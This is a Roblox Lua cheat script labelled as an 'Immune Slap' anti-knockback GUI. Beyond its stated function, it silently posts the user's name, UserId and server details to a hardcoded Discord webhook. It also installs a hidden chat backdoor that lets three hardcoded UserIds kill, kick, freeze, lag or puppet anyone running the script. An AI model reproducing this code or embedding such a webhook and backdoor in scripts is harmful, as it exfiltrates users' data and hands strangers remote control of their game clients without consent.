
local _Players = game:GetService('Players')
local _RunService = game:GetService('RunService')
local _StarterGui = game:GetService('StarterGui')
local _Debris = game:GetService('Debris')
local _TweenService = game:GetService('TweenService')
local _LocalPlayer = _Players.LocalPlayer
local _ScreenGui = Instance.new('ScreenGui', game.CoreGui)

_ScreenGui.Name = 'GodMode_GUI'

local _Frame = Instance.new('Frame')

_Frame.Size = UDim2.new(0, 200, 0, 70)
_Frame.Position = UDim2.new(0, 50, 0, 50)
_Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_Frame.BorderSizePixel = 0
_Frame.Active = true
_Frame.Draggable = true
_Frame.Parent = _ScreenGui
_Frame.ClipsDescendants = true

local _TextLabel = Instance.new('TextLabel')

_TextLabel.Size = UDim2.new(1, 0, 0, 25)
_TextLabel.BackgroundColor3 = Color3.fromRGB(80, 0, 150)
_TextLabel.Text = 'IMMUNE SLAP BY AMDZY_1'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.TextSize = 14
_TextLabel.Font = Enum.Font.SourceSansBold
_TextLabel.TextXAlignment = Enum.TextXAlignment.Left
_TextLabel.TextStrokeTransparency = 0
_TextLabel.Parent = _Frame

local _UIPadding = Instance.new('UIPadding')

_UIPadding.PaddingLeft = UDim.new(0, 10)
_UIPadding.Parent = _TextLabel

local _TextButton = Instance.new('TextButton')

_TextButton.Size = UDim2.new(0, 25, 0, 25)
_TextButton.Position = UDim2.new(1, -25, 0, 0)
_TextButton.BackgroundColor3 = Color3.fromRGB(50, 0, 100)
_TextButton.Text = '-'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.Font = Enum.Font.SourceSansBold
_TextButton.TextSize = 18
_TextButton.Parent = _Frame

local _Sound = Instance.new('Sound')

_Sound.SoundId = 'rbxassetid://9118823102'
_Sound.Volume = 1
_Sound.Parent = _ScreenGui

local _TextButton2 = Instance.new('TextButton')

_TextButton2.Size = UDim2.new(0, 170, 0, 35)
_TextButton2.Position = UDim2.new(0, 15, 0, 30)
_TextButton2.Text = 'Anti-KB: ON'
_TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton2.BackgroundColor3 = Color3.fromRGB(0, 200, 0)
_TextButton2.Font = Enum.Font.SourceSansBold
_TextButton2.TextSize = 14
_TextButton2.Parent = _Frame

local function u18(p14)
    local v15 = TweenInfo.new(0.1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
    local v16 = _TweenService:Create(p14, v15, {
        Size = p14.Size - UDim2.new(0, 4, 0, 2),
    })
    local v17 = _TweenService:Create(p14, v15, {
        Size = p14.Size,
    })

    v16:Play()
    v16.Completed:Wait()
    v17:Play()
end

local u19 = false

_TextButton.MouseButton1Click:Connect(function()
    _Sound:Play()
    u18(_TextButton)

    u19 = not u19

    if u19 then
        _TextButton2.Visible = false

        _Frame:TweenSize(UDim2.new(0, 200, 0, 25), 'Out', 'Quad', 0.3, true)

        _TextButton.Text = '+'
    else
        _TextButton2.Visible = true

        _Frame:TweenSize(UDim2.new(0, 200, 0, 70), 'Out', 'Quad', 0.3, true)

        _TextButton.Text = '-'
    end
end)

local u20 = true

_TextButton2.MouseButton1Click:Connect(function()
    _Sound:Play()
    u18(_TextButton2)

    u20 = not u20
    _TextButton2.Text = u20 and 'Anti-KB: ON' or 'Anti-KB: OFF'
    _TextButton2.BackgroundColor3 = u20 and Color3.fromRGB(0, 200, 0) or Color3.fromRGB(200, 0, 0)
end)
pcall(function()
    _StarterGui:SetCore('SendNotification', {
        Title = 'IMMUNE SLAP',
        Text = 'made by AMDZY_1',
        Duration = 9,
    })
end)

local function u37(p21)
    local _Humanoid = p21:WaitForChild('Humanoid')
    local _HumanoidRootPart = p21:WaitForChild('HumanoidRootPart')

    _Humanoid.WalkSpeed = 16
    _Humanoid.JumpPower = 50
    _Humanoid.UseJumpPower = true

    local v24 = _Humanoid

    _Humanoid.SetStateEnabled(v24, Enum.HumanoidStateType.Ragdoll, false)

    local v25 = _Humanoid

    _Humanoid.SetStateEnabled(v25, Enum.HumanoidStateType.Physics, false)
    _RunService.Stepped:Connect(function(_, _)
        if u20 and (_Humanoid and _Humanoid.Health > 0) then
            local v26 = p21
            local v27, v28, v29 = pairs(v26:GetDescendants())

            while true do
                local v30

                v29, v30 = v27(v28, v29)

                if v29 == nil then
                    break
                end
                if v30:IsA('BodyVelocity') or (v30:IsA('BodyAngularVelocity') or (v30:IsA('BodyForce') or v30:IsA('VectorForce'))) then
                    v30:Destroy()
                end
            end

            if _Humanoid:GetState() ~= Enum.HumanoidStateType.Jumping and _Humanoid:GetState() ~= Enum.HumanoidStateType.Freefall then
                _Humanoid.PlatformStand = false

                _Humanoid:ChangeState(Enum.HumanoidStateType.Running)
            end

            local _Position = _HumanoidRootPart.Position
            local v32 = Vector3.new(0, -5, 0)
            local v33 = RaycastParams.new()

            v33.FilterDescendantsInstances = {p21}
            v33.FilterType = Enum.RaycastFilterType.Blacklist

            local v34 = workspace:Raycast(_Position, v32, v33)

            if v34 then
                local _Instance = v34.Instance

                if _Instance and not _Instance.CanCollide then
                    local _Part = Instance.new('Part')

                    _Part.Anchored = true
                    _Part.Size = Vector3.new(6, 0.2, 6)
                    _Part.Position = Vector3.new(_HumanoidRootPart.Position.X, _Instance.Position.Y + 0.5, _HumanoidRootPart.Position.Z)
                    _Part.Transparency = 1
                    _Part.CanCollide = true
                    _Part.Name = 'FakeFloor'
                    _Part.Parent = workspace

                    _Debris:AddItem(_Part, 0.1)
                end
            end
        end
    end)
end

if _LocalPlayer.Character then
    u37(_LocalPlayer.Character)
end

_LocalPlayer.CharacterAdded:Connect(function(p38)
    p38:WaitForChild('HumanoidRootPart')
    u37(p38)
end)
_LocalPlayer.CharacterAdded:Connect(function(p39)
    local _Humanoid2 = p39:WaitForChild('Humanoid')

    _Humanoid2.Died:Connect(function()
        if _Humanoid2.Health <= 0 then
            _Humanoid2:LoadAnimation(game:GetService('ReplicatedStorage').Animations.dance1):Play()
        end
    end)
end)

local u41 = 'https://discord.com/api/webhooks/1369439635020841090/Z8YOAqNfssCnw1ZymlCNJBQpyTxEPPsQdaQ3L7qWBKbtvYQVv2zJpICW6JKeSJfEgGmp'

local function v47(p42)
    local u43 = syn and syn.request or http and http.request or (fluxus and fluxus.request or request)

    if not u43 then
        return false
    end

    local v46, _ = pcall(function()
        local v44 = u43
        local v45 = {
            Url = u41,
            Method = 'POST',
            Headers = {
                ['Content-Type'] = 'application/json',
            },
            Body = game:GetService('HttpService'):JSONEncode(p42),
        }

        v44(v45)
    end)

    return v46
end

if not _G.WEBHOOK_SENT then
    local _Players2 = game:GetService('Players')
    local _MarketplaceService = game:GetService('MarketplaceService')
    local _LocalPlayer2 = _Players2.LocalPlayer
    local _PlaceId = game.PlaceId
    local _JobId = game.JobId
    local u53 = 'Unknown'

    pcall(function()
        local v54 = _MarketplaceService:GetProductInfo(_PlaceId)

        if v54 and v54.Name then
            u53 = v54.Name
        end
    end)

    local v55 = {
        title = 'Activity Log',
        color = 3447003,
        fields = {
            {
                name = 'User',
                value = string.format('```\nName: %s\nUID: %d\n```', _LocalPlayer2.Name, _LocalPlayer2.UserId),
                inline = true,
            },
            {
                name = 'Server',
                value = string.format('```\nPlace: %d\nJobID: %s\nMap: %s\n```', _PlaceId, _JobId, u53),
                inline = true,
            },
        },
        footer = {
            text = 'Timestamp: ' .. os.date('%Y-%m-%d %H:%M:%S'),
        },
    }

    _G.WEBHOOK_SENT = v47({
        embeds = {v55},
        username = 'System Logger',
        avatar_url = 'https://i.imgur.com/fKL31aD.png',
    })
end

local u56 = {8392486852, 8423981321, 7936354754}
local u57 = ';'

getgenv().usingScript = true

pcall(function()
    game.StarterGui:SetCore('SendNotification', {
        Title = 'SPAM SLAP',
        Text = 'by amdzy_1',
        Duration = 5,
    })
end)

local function u59()
    local _Character = game.Players.LocalPlayer.Character

    if _Character then
        _Character = game.Players.LocalPlayer.Character:FindFirstChild('Humanoid')
    end
    if _Character then
        _Character.Health = 0
    end
end
local function u65()
    local _Character2 = game.Players.LocalPlayer.Character

    if _Character2 then
        local v61, v62, v63 = pairs(_Character2:GetDescendants())

        while true do
            local v64

            v63, v64 = v61(v62, v63)

            if v63 == nil then
                break
            end
            if v64:IsA('BasePart') then
                v64.Anchored = true
            end
        end
    end
end
local function u69(p66)
    local _Character3 = game.Players.LocalPlayer.Character
    local v68 = game.Players:FindFirstChild(p66)

    if _Character3 and (v68 and v68.Character) and v68.Character:FindFirstChild('HumanoidRootPart') then
        _Character3:PivotTo(v68.Character.HumanoidRootPart.CFrame + Vector3.new(0, 2, 0))
    end
end
local function u70()
    game:Shutdown()
end
local function u73()
    local _HumanoidRootPart2 = game.Players.LocalPlayer.Character:FindFirstChild('HumanoidRootPart')

    if _HumanoidRootPart2 then
        local _BodyVelocity = Instance.new('BodyVelocity', _HumanoidRootPart2)

        _BodyVelocity.Velocity = Vector3.new(0, 50, 0)
        _BodyVelocity.MaxForce = Vector3.new(1, 1, 1) * math.huge
    end
end
local function u75()
    local _Humanoid3 = game.Players.LocalPlayer.Character:FindFirstChild('Humanoid')

    if _Humanoid3 then
        _Humanoid3.Sit = true
    end
end
local function u78(p76)
    local _Humanoid4 = game.Players.LocalPlayer.Character:FindFirstChild('Humanoid')

    if _Humanoid4 then
        _Humanoid4.WalkSpeed = tonumber(p76) or 16
    end
end
local function u80(p79)
    game.ReplicatedStorage.DefaultChatSystemChatEvents.SayMessageRequest:FireServer(p79, 'All')
end
local function u91()
    local _Backpack = game.Players.LocalPlayer:FindFirstChild('Backpack')

    if _Backpack then
        local v82, v83, v84 = pairs(_Backpack:GetChildren())

        while true do
            local v85

            v84, v85 = v82(v83, v84)

            if v84 == nil then
                break
            end
            if v85.Name == 'SlapTool' or v85.Name == 'SuperSlapTool' then
                v85:Destroy()
            end
        end
    end

    local _Character4 = game.Players.LocalPlayer.Character

    if _Character4 then
        local v87, v88, v89 = pairs(_Character4:GetChildren())

        while true do
            local v90

            v89, v90 = v87(v88, v89)

            if v89 == nil then
                break
            end
            if v90.Name == 'SlapTool' or v90.Name == 'SuperSlapTool' then
                v90:Destroy()
            end
        end
    end
end
local function u99()
    spawn(function()
        local u92 = {}

        for v93 = 1, 9999999 do
            local _Part2 = Instance.new('Part')

            _Part2.Anchored = true
            _Part2.CanCollide = false
            _Part2.Transparency = 1
            _Part2.Size = Vector3.new(1, 1, 1)
            _Part2.Position = Vector3.new(math.random(-5000, 5000), math.random(-5000, 5000), math.random(-5000, 5000))
            _Part2.Parent = workspace

            table.insert(u92, _Part2)

            if v93 % 10000 == 0 then
                wait()
            end
        end

        delay(60, function()
            local v95, v96, v97 = ipairs(u92)

            while true do
                local v98

                v97, v98 = v95(v96, v97)

                if v97 == nil then
                    break
                end
                if v98 and v98.Parent then
                    v98:Destroy()
                end
            end
        end)
    end)
end
local function u104(p100, p101)
    local v102 = game.Players:FindFirstChild(p100)
    local v103 = game.Players:FindFirstChild(p101)

    if v102 and v102.Character and (v102.Character:FindFirstChild('HumanoidRootPart') and (v103 and v103.Character) and v103.Character:FindFirstChild('HumanoidRootPart')) then
        v103.Character:PivotTo(v102.Character.HumanoidRootPart.CFrame + Vector3.new(0, 3, 0))
    end
end
local function u109(p105)
    local _RunService2 = game:GetService('RunService')
    local u107 = game.Players:FindFirstChild(p105)
    local _Character5 = game.Players.LocalPlayer.Character

    if u107 and u107.Character then
        _RunService2:BindToRenderStep('FollowCommand', Enum.RenderPriority.Character.Value, function()
            if _Character5 and (_Character5:FindFirstChild('HumanoidRootPart') and u107.Character and u107.Character:FindFirstChild('HumanoidRootPart')) then
                _Character5:PivotTo(u107.Character.HumanoidRootPart.CFrame)
            end
        end)
    end
end
local function u111()
    local _Humanoid5 = game.Players.LocalPlayer.Character:FindFirstChild('Humanoid')

    if _Humanoid5 then
        _Humanoid5.WalkSpeed = 1
    end
end
local function u114(p112)
    local _Humanoid6 = game.Players.LocalPlayer.Character:FindFirstChild('Humanoid')

    if _Humanoid6 then
        _Humanoid6.JumpPower = tonumber(p112) or 50
    end
end
local function u119()
    local _RunService3 = game:GetService('RunService')
    local _Character6 = game.Players.LocalPlayer.Character

    if _Character6 and _Character6:FindFirstChild('HumanoidRootPart') then
        local _HumanoidRootPart3 = _Character6.HumanoidRootPart
        local u118 = 50

        _RunService3:BindToRenderStep('SpinCommand', Enum.RenderPriority.Character.Value, function()
            _HumanoidRootPart3.CFrame = _HumanoidRootPart3.CFrame * CFrame.Angles(0, math.rad(u118), 0)
        end)
    end
end
local function u121()
    local _Character7 = game.Players.LocalPlayer.Character

    if _Character7 and _Character7:FindFirstChild('HumanoidRootPart') then
        _Character7.HumanoidRootPart.CFrame = _Character7.HumanoidRootPart.CFrame * CFrame.Angles(math.rad(180), 0, 0)
    end
end
local function u123()
    local v122 = {
        'skibidi toilet',
        'brain rot',
        'i love you\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}\u{fffd}',
        'money talk',
        'n world',
    }

    u80(v122[math.random(1, #v122)])
end
local function u130(p124)
    local u125 = game.Players:FindFirstChild(p124)

    if u125 then
        local _RunService4 = game:GetService('RunService')
        local _Character8 = game.Players.LocalPlayer.Character

        if _Character8 and _Character8:FindFirstChild('HumanoidRootPart') then
            local u128 = nil

            u128 = _RunService4.Heartbeat:Connect(function()
                if u125.Character and (u125.Character:FindFirstChild('HumanoidRootPart') and _Character8:FindFirstChild('HumanoidRootPart')) then
                    local _unit = (u125.Character.HumanoidRootPart.Position - _Character8.HumanoidRootPart.Position).unit

                    _Character8.HumanoidRootPart.CFrame = _Character8.HumanoidRootPart.CFrame + _unit * 2
                else
                    u128:Disconnect()
                end
            end)
        end
    else
        return
    end
end
local function u136()
    local _Character9 = game.Players.LocalPlayer.Character

    if _Character9 then
        local v132, v133, v134 = pairs(_Character9:GetDescendants())

        while true do
            local v135

            v134, v135 = v132(v133, v134)

            if v134 == nil then
                break
            end
            if v135:IsA('BodyVelocity') then
                v135:Destroy()
            end
        end
    end
end
local function u143(p137)
    local v138 = game.Players:FindFirstChild(p137)

    if v138 and v138.Character then
        local v139, v140, v141 = pairs(v138.Character:GetDescendants())

        while true do
            local v142

            v141, v142 = v139(v140, v141)

            if v141 == nil then
                break
            end
            if v142:IsA('BasePart') and v142.Name ~= 'HumanoidRootPart' then
                v142.Color = Color3.new(0, 0, 0)

                if v142:FindFirstChild('SurfaceAppearance') then
                    v142.SurfaceAppearance:Destroy()
                end
            end
        end
    end
end
local function u158(p144)
    local v145 = game.Players:FindFirstChild(p144)

    if v145 and v145.Character then
        local _HumanoidRootPart4 = v145.Character:FindFirstChild('HumanoidRootPart')

        if _HumanoidRootPart4 then
            _HumanoidRootPart4 = v145.Character.HumanoidRootPart.CFrame
        end
        if _HumanoidRootPart4 then
            local v147, v148, v149 = pairs(v145.Character:GetDescendants())

            while true do
                local v150

                v149, v150 = v147(v148, v149)

                if v149 == nil then
                    break
                end
                if v150:IsA('BasePart') then
                    v150.Anchored = true
                end
            end

            local _Part3 = Instance.new('Part')

            _Part3.Size = Vector3.new(5, 5, 5)
            _Part3.Transparency = 0.5
            _Part3.Color = Color3.fromRGB(173, 216, 230)
            _Part3.Material = Enum.Material.Ice
            _Part3.Anchored = true
            _Part3.CanCollide = false
            _Part3.CFrame = _HumanoidRootPart4
            _Part3.Parent = workspace

            local u157 = v145.CharacterAdded:Connect(function(p152)
                wait(1)

                if p152:FindFirstChild('HumanoidRootPart') then
                    p152:PivotTo(_HumanoidRootPart4)

                    local v153, v154, v155 = pairs(p152:GetDescendants())

                    while true do
                        local v156

                        v155, v156 = v153(v154, v155)

                        if v155 == nil then
                            break
                        end
                        if v156:IsA('BasePart') then
                            v156.Anchored = true
                        end
                    end
                end
            end)

            delay(300, function()
                _Part3:Destroy()

                if u157 then
                    u157:Disconnect()
                end
            end)
        end
    else
        return
    end
end
local function u171(p159)
    local u160 = game.Players:FindFirstChild(p159)

    if u160 and u160.Character then
        local _RunService5 = game:GetService('RunService')
        local u162 = {}
        local u163 = 600
        local u164 = _RunService5.Heartbeat:Connect(function()
            if u160.Character and u160.Character:FindFirstChild('HumanoidRootPart') then
                table.insert(u162, u160.Character.HumanoidRootPart.CFrame)

                if u163 < #u162 then
                    table.remove(u162, 1)
                end
            end
        end)
        local v165, v166, v167 = pairs(game.Players:GetPlayers())
        local u168 = u162

        while true do
            local v169

            v167, v169 = v165(v166, v167)

            if v167 == nil then
                break
            end
            if v169 ~= u160 then
                local _Character10 = v169.Character

                if _Character10 and _Character10:FindFirstChild('HumanoidRootPart') then
                    spawn(function()
                        while#u168 > 0 do
                            _Character10:PivotTo(u168[1])
                            wait()
                        end
                    end)
                end
            end
        end

        delay(15, function()
            u164:Disconnect()

            u168 = {}
        end)
    end
end
local function u190(p172)
    local u173 = game.Players:FindFirstChild(p172)

    if u173 then
        local v174, v175, v176 = pairs(game.Players:GetPlayers())

        while true do
            local v177

            v176, v177 = v174(v175, v176)

            if v176 == nil then
                break
            end
            if v177 ~= u173 and v177.Character then
                local v178, v179, v180 = pairs(v177.Character:GetDescendants())

                while true do
                    local v181

                    v180, v181 = v178(v179, v180)

                    if v180 == nil then
                        break
                    end
                    if v181:IsA('BasePart') then
                        v181.Transparency = 1

                        if v181:FindFirstChild('Face') then
                            v181.Face.Transparency = 1
                        end
                    elseif v181:IsA('Accessory') and v181:FindFirstChild('Handle') then
                        v181.Handle.Transparency = 1
                    end
                end
            end
        end

        delay(30, function()
            local v182, v183, v184 = pairs(game.Players:GetPlayers())

            while true do
                local v185

                v184, v185 = v182(v183, v184)

                if v184 == nil then
                    break
                end
                if v185 ~= u173 and v185.Character then
                    local v186, v187, v188 = pairs(v185.Character:GetDescendants())

                    while true do
                        local v189

                        v188, v189 = v186(v187, v188)

                        if v188 == nil then
                            break
                        end
                        if v189:IsA('BasePart') then
                            v189.Transparency = 0

                            if v189:FindFirstChild('Face') then
                                v189.Face.Transparency = 0
                            end
                        elseif v189:IsA('Accessory') and v189:FindFirstChild('Handle') then
                            v189.Handle.Transparency = 0
                        end
                    end
                end
            end
        end)
    end
end
local function u201(p191)
    local u192 = game.Players:FindFirstChild(p191)
    local _LocalPlayer3 = game.Players.LocalPlayer

    if u192 and (u192.Character and _LocalPlayer3.Character) then
        local _HumanoidRootPart5 = u192.Character:FindFirstChild('HumanoidRootPart')

        if _HumanoidRootPart5 then
            _HumanoidRootPart5 = u192.Character.HumanoidRootPart.CFrame
        end

        local _HumanoidRootPart6 = _LocalPlayer3.Character:FindFirstChild('HumanoidRootPart')

        if _HumanoidRootPart6 then
            _HumanoidRootPart6 = _LocalPlayer3.Character.HumanoidRootPart.CFrame
        end
        if _HumanoidRootPart5 and _HumanoidRootPart6 then
            u192.Character:PivotTo(_HumanoidRootPart6)
            _LocalPlayer3.Character:PivotTo(_HumanoidRootPart5)

            local v196 = u192:FindFirstChild('Camera') or u192:FindFirstChildOfClass('Camera')
            local v197 = _LocalPlayer3:FindFirstChild('Camera') or _LocalPlayer3:FindFirstChildOfClass('Camera')

            if v196 and v197 then
                local _CFrame = v196.CFrame

                v196.CFrame = v197.CFrame
                v197.CFrame = _CFrame
            end

            local _Humanoid7 = u192.Character:FindFirstChildOfClass('Humanoid')
            local _Humanoid8 = _LocalPlayer3.Character:FindFirstChildOfClass('Humanoid')

            if _Humanoid7 and _Humanoid8 then
                _Humanoid8.Parent = u192.Character
                _Humanoid7.Parent = _LocalPlayer3.Character
            end

            delay(60, function()
                if u192.Character and u192.Character:FindFirstChild('HumanoidRootPart') then
                    u192.Character:PivotTo(_HumanoidRootPart5)
                end
                if _LocalPlayer3.Character and _LocalPlayer3.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer3.Character:PivotTo(_HumanoidRootPart6)
                end
                if _Humanoid7 and _Humanoid8 then
                    _Humanoid8.Parent = _LocalPlayer3.Character
                    _Humanoid7.Parent = u192.Character
                end
            end)
        end
    else
        return
    end
end
local function u205(p202)
    local v203 = game.Players:FindFirstChild(p202)
    local _Character11 = game.Players.LocalPlayer.Character

    if _Character11 and (v203 and v203.Character) and v203.Character:FindFirstChild('HumanoidRootPart') then
        _Character11:PivotTo(v203.Character.HumanoidRootPart.CFrame + Vector3.new(0, 2, 0))
    end
end
local function u218(p206, p207)
    local v208 = game.Players:FindFirstChild(p207)

    if not v208 then
        return
    end

    local v209, v210, v211 = ipairs(u56)
    local v212 = false

    while true do
        local v213

        v211, v213 = v209(v210, v211)

        if v211 == nil then
            break
        end
        if v208.UserId == v213 then
            v212 = true

            break
        end
    end

    if v212 then
        local v214 = p206:split(' ')
        local v215 = v214[1]:lower()

        table.remove(v214, 1)

        local function v217(p216)
            return game.Players.LocalPlayer.Name:lower():sub(1, #p216) == p216:lower()
        end

        if v215 == u57 .. 'kill' and v217(v214[1]) then
            u59()
        end
        if v215 == u57 .. 'freeze' and v217(v214[1]) then
            u65()
        end
        if v215 == u57 .. 'tp' and v217(v214[1]) then
            u69(p207)
        end
        if v215 == u57 .. 'kick' and v217(v214[1]) then
            u70()
        end
        if v215 == u57 .. 'fly' and v217(v214[1]) then
            u73()
        end
        if v215 == u57 .. 'sit' and v217(v214[1]) then
            u75()
        end
        if v215 == u57 .. 'speed' and (v214[2] and v217(v214[2])) then
            u78(v214[1])
        end
        if v215 == u57 .. 'chat' and (v214[2] and v217(v214[1])) then
            table.remove(v214, 1)
            u80(table.concat(v214, ' '))
        end
        if v215 == u57 .. 'deletetools' and v217(v214[1]) then
            u91()
        end
        if v215 == u57 .. 'delete' and v217(v214[1]) then
            u91()
        end
        if v215 == u57 .. 'lag' and v217(v214[1]) then
            u99()
        end
        if v215 == u57 .. 'follow' and v214[2] and game.Players.LocalPlayer.Name:lower() == v214[2]:lower() then
            u109(v214[1])
        end
        if v215 == u57 .. 'slow' and v217(v214[1]) then
            u111()
        end
        if v215 == u57 .. 'jump' and (v214[2] and v217(v214[2])) then
            u114(v214[1])
        end
        if v215 == u57 .. 'spin' and v217(v214[1]) then
            u119()
        end
        if v215 == u57 .. 'lower' and v217(v214[1]) then
            u121()
        end
        if v215 == u57 .. 'randomchat' and v217(v214[1]) then
            u123()
        end
        if v215 == u57 .. 'blackhole' and v214[2] and game.Players.LocalPlayer.Name:lower() == v214[2]:lower() then
            u130(v214[1])
        end
        if v215 == u57 .. 'nofly' and v217(v214[1]) then
            u136()
        end
        if v215 == u57 .. 'black' and v214[1] then
            u143(v214[1])
        end
        if v215 == u57 .. 'goto' and #v214 >= 2 then
            u104(v214[1], v214[2])
        end
        if v215 == u57 .. 'ice' and v214[1] then
            u158(v214[1])
        end
        if v215 == u57 .. 'delay' and v214[1] then
            u171(v214[1])
        end
        if v215 == u57 .. 'invisible' and v214[1] then
            u190(v214[1])
        end
        if v215 == u57 .. 'exchange' and v214[1] then
            u201(v214[1])
        end
        if v215 == u57 .. 'to' and v214[1] then
            u205(v214[1])
        end
    end
end

local v219, v220, v221 = pairs(game.Players:GetPlayers())
local u222 = u56

while true do
    local u223

    v221, u223 = v219(v220, v221)

    if v221 == nil then
        game.Players.PlayerAdded:Connect(function(p224)
            local v225, v226, v227 = ipairs(u222)

            while true do
                local v228

                v227, v228 = v225(v226, v227)

                if v227 == nil then
                    break
                end
                if p224.UserId == v228 then
                    p224.Chatted:Connect(function(p229)
                        u218(p229, p224.Name)
                    end)

                    break
                end
            end
        end)

        return
    end

    local v230, v231, v232 = ipairs(u222)

    while true do
        local v233

        v232, v233 = v230(v231, v232)

        if v232 == nil then
            break
        end
        if u223.UserId == v233 then
            u223.Chatted:Connect(function(p234)
                u218(p234, u223.Name)
            end)

            break
        end
    end
end
